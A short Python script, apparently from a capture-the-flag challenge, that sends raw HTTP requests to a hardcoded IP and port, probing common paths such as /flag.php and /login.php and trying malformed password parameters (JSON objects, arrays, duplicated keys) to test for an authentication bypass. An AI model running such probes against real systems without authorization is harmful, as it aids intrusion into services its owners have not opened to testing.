import socket
H="211.103.180.146"; P=34520
def raw(data, timeout=15):
    s=socket.create_connection((H,P), timeout=timeout); s.sendall(data)
    out=b""
    try:
        while True:
            c=s.recv(65536)
            if not c: break
            out+=c
    except Exception: pass
    s.close()
    return out

def show(label, req):
    r=raw(req)
    head,_,body=r.partition(b"\r\n\r\n")
    print(f"[{label}]\n   status={head.split(chr(13).encode())[0].decode()!r} len={len(body)}")
    print(f"   body={body[:300]!r}")

print("########## A) 探路: 常见入口 ##########")
for path in ["/", "/flag.php", "/index.php", "/api.php", "/check.php", "/login.php", "/auth.php"]:
    show("GET "+path, f"GET {path} HTTP/1.1\r\nHost: {H}:{P}\r\nConnection: close\r\n\r\n".encode())

print()
print("########## B) 题面代码形态: ?password=... ##########")
for qs in ['password={"a":1}', 'password[]=1', 'password={"a":1}&password={"a":1}']:
    show("GET /?"+qs, f"GET /?{qs} HTTP/1.1\r\nHost: {H}:{P}\r\nConnection: close\r\n\r\n".encode())
